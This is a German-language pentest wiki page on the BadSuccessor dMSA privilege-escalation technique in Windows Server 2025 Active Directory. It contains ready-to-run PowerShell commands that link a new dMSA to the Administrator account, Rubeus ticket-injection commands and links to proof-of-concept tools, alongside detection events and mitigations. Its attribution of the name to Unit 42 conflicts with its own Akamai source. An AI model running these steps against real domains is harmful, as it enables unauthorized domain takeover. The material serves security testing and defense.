# <span class="translation-source-anchor" id="badsuccessor-privilege-escalation-via-delegated-msa-migration-abuse"></span>BadSuccessor: Rechteausweitung durch Missbrauch der delegierten dMSA-Migration

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>Überblick

Delegierte verwaltete Dienstkonten (**dMSA**) sind die Nachfolger der nächsten Generation von **gMSA** und werden mit Windows Server 2025 eingeführt.  Ein legitimer Migrationsworkflow ermöglicht Administratoren, ein *altes* Konto (Benutzer-, Computer- oder Dienstkonto) durch eine dMSA zu ersetzen und dabei Berechtigungen transparent beizubehalten.  Der Workflow wird über PowerShell-Cmdlets wie `Start-ADServiceAccountMigration` und `Complete-ADServiceAccountMigration` bereitgestellt und stützt sich auf zwei LDAP-Attribute des **dMSA-Objekts**:

* **`msDS-ManagedAccountPrecededByLink`** – *DN-Link* zum abgelösten (alten) Konto.
* **`msDS-DelegatedMSAState`**       – Migrationsstatus (`0` = keiner, `1` = läuft, `2` = *abgeschlossen*).<sup>[[1]](#references)</sup>

Kann ein Angreifer **beliebige** dMSAs innerhalb einer OU erstellen und diese beiden Attribute direkt manipulieren, behandeln LSASS und der KDC die dMSA als *Nachfolger* des verknüpften Kontos.  Authentifiziert sich der Angreifer anschließend als dMSA, **erbt er alle Berechtigungen des verknüpften Kontos** – bis hin zu **Domänenadministrator** , wenn das Administratorkonto verknüpft ist.<sup>[[1]](#references)</sup>

Diese Technik wurde 2025 von Unit 42 als **BadSuccessor** bezeichnet. Microsoft wies ihr später die Kennung **CVE-2025-53779** zu und veröffentlichte im **August 2025** ein Sicherheitsupdate. Die Technik ist weiterhin für nicht gepatchte Windows-Server-2025-Umgebungen und für die Prüfung gefährlicher OU-Delegierungen relevant.<sup>[[1]](#references)[[2]](#references)[[6]](#references)</sup>

Auf gepatchten Domänencontrollern kann eine [zweiseitige dMSA-Migration](acl-persistence-abuse/BadSuccessor.md#bettersuccessor-after-the-kdc-patch) weiterhin ein Zielkonto gefährden, wenn der Angreifer auch dessen Migrationsattribute ändern kann. Dies ist enger gefasst als der ursprüngliche Angriff auf beliebige Zielkonten.

### <span class="translation-source-anchor" id="attack-prerequisites"></span>Voraussetzungen für den Angriff

1. Ein Konto, das *berechtigt* ist, Objekte innerhalb einer **Organisationseinheit (OU)** zu erstellen, *und* mindestens eines der folgenden Rechte besitzt:
   * `Create Child` → **`msDS-DelegatedManagedServiceAccount`** -Objektklasse
   * `Create Child` → **`All Objects`** (generelle Erstellung)
2. Netzwerkverbindung zu LDAP und Kerberos (typisches Szenario mit Domänenbeitritt / Remote-Angriff).<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="enumerating-vulnerable-ous"></span>Verwundbare OUs ermitteln

Unit 42 veröffentlichte ein PowerShell-Hilfsskript, das die Sicherheitsbeschreibungen jeder OU analysiert und die erforderlichen ACEs hervorhebt:<sup>[[1]](#references)</sup>

```powershell
Get-BadSuccessorOUPermissions.ps1 -Domain contoso.local
```

Im Hintergrund führt das Skript eine seitenweise LDAP-Suche nach `(objectClass=organizationalUnit)` aus und überprüft jedes `nTSecurityDescriptor` auf

* `ADS_RIGHT_DS_CREATE_CHILD` (0x0001)
* `Active Directory Schema ID: 31ed51fa-77b1-4175-884a-5c6f3f6f34e8` (Objektklasse *msDS-DelegatedManagedServiceAccount*)

## <span class="translation-source-anchor" id="exploitation-steps"></span>Schritte zur Ausnutzung

Sobald eine beschreibbare OU identifiziert ist, ist der Angriff nur noch 3 LDAP-Schreibvorgänge entfernt:<sup>[[1]](#references)</sup>

```powershell
# 1. Create a new delegated MSA inside the delegated OU
New-ADServiceAccount -Name attacker_dMSA \
                     -DNSHostName host.contoso.local \
                     -Path "OU=DelegatedOU,DC=contoso,DC=com"

# 2. Point the dMSA to the target account (e.g. Domain Admin)
Set-ADServiceAccount attacker_dMSA -Add \
    @{msDS-ManagedAccountPrecededByLink="CN=Administrator,CN=Users,DC=contoso,DC=com"}

# 3. Mark the migration as *completed*
Set-ADServiceAccount attacker_dMSA -Replace @{msDS-DelegatedMSAState=2}
```

Nach der Replikation kann sich der Angreifer einfach als `attacker_dMSA$` **anmelden** oder ein Kerberos-TGT anfordern – Windows erstellt das Token des *abgelösten* Kontos.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="automation"></span>Automatisierung

Mehrere öffentliche PoCs kapseln den gesamten Ablauf einschließlich Kennwortabruf und Ticketverwaltung:

* SharpSuccessor (C#) – [https://github.com/logangoins/SharpSuccessor](https://github.com/logangoins/SharpSuccessor)<sup>[[3]](#references)</sup>
* BadSuccessor.ps1 (PowerShell) – [https://github.com/LuemmelSec/Pentest-Tools-Collection/blob/main/tools/ActiveDirectory/BadSuccessor.ps1](https://github.com/LuemmelSec/Pentest-Tools-Collection/blob/main/tools/ActiveDirectory/BadSuccessor.ps1)<sup>[[4]](#references)</sup>
* NetExec-Modul – `badsuccessor` (Python) – [https://github.com/Pennyw0rth/NetExec](https://github.com/Pennyw0rth/NetExec)<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="post-exploitation"></span>Nach der Ausnutzung

```powershell
# Request a TGT for the dMSA and inject it (Rubeus)
Rubeus asktgt /user:attacker_dMSA$ /password:<ClearTextPwd> /domain:contoso.local
Rubeus ptt /ticket:<Base64TGT>

# Access Domain Admin resources
dir \\DC01\C$
```

## <span class="translation-source-anchor" id="detection--hunting"></span>Erkennung und Suche nach Bedrohungen

Aktivieren Sie die **Objektüberwachung** für OUs und überwachen Sie die folgenden Windows-Sicherheitsereignisse:<sup>[[1]](#references)[[2]](#references)</sup>

* **5137** – Erstellung des **dMSA** -Objekts
* **5136** – Änderung von **`msDS-ManagedAccountPrecededByLink`**
* **4662** – Änderungen bestimmter Attribute
  * GUID `2f5c138a-bd38-4016-88b4-0ec87cbb4919` → `msDS-DelegatedMSAState`
  * GUID `a0945b2b-57a2-43bd-b327-4d112a4e8bd1` → `msDS-ManagedAccountPrecededByLink`
* **2946** – Ausstellung eines TGT für das dMSA

Die Korrelation von `4662` (Attributänderung), `4741` (Erstellung eines Computer-/Dienstkontos) und `4624` (anschließende Anmeldung) macht BadSuccessor-Aktivitäten schnell sichtbar. XDR-Lösungen wie **XSIAM** enthalten sofort einsatzbereite Abfragen (siehe Referenzen).<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="mitigation"></span>Abwehrmaßnahmen

* Installieren Sie das Microsoft-Sicherheitsupdate für **CVE-2025-53779** und überprüfen Sie den Patchstand aller Domänencontroller mit Windows Server 2025.<sup>[[6]](#references)</sup>
* Wenden Sie das Prinzip der **geringsten Berechtigungen** an – delegieren Sie die Verwaltung von *Dienstkonten* nur an vertrauenswürdige Rollen.
* Entfernen Sie `Create Child` / `msDS-DelegatedManagedServiceAccount` aus OUs, die dies nicht ausdrücklich benötigen.
* Überwachen Sie die oben aufgeführten Ereignis-IDs und lösen Sie einen Alarm aus, wenn *Identitäten außerhalb von Tier 0* dMSAs erstellen oder bearbeiten.

## <span class="translation-source-anchor" id="see-also"></span>Siehe auch


{{#ref}}
golden-dmsa-gmsa.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [BadSuccessor: Missbrauch von dMSA zur Ausweitung von Berechtigungen in Active Directory – Akamai](https://www.akamai.com/blog/security-research/abusing-dmsa-for-privilege-escalation-in-active-directory)
- [2] [Unit42 – Wenn gute Konten schlecht werden: Ausnutzung delegierter verwalteter Dienstkonten](https://unit42.paloaltonetworks.com/badsuccessor-attack-vector/)
- [3] [SharpSuccessor-PoC](https://github.com/logangoins/SharpSuccessor)
- [4] [BadSuccessor.ps1 – Pentest-Tools-Sammlung](https://github.com/LuemmelSec/Pentest-Tools-Collection/blob/main/tools/ActiveDirectory/BadSuccessor.ps1)
- [5] [NetExec-BadSuccessor-Modul](https://github.com/Pennyw0rth/NetExec/blob/main/nxc/modules/badsuccessor.py)
- [6] [Microsoft-Sicherheitsreaktionszentrum – CVE-2025-53779](https://msrc.microsoft.com/update-guide/vulnerability/CVE-2025-53779)

{{#include ../../banners/hacktricks-training.md}}
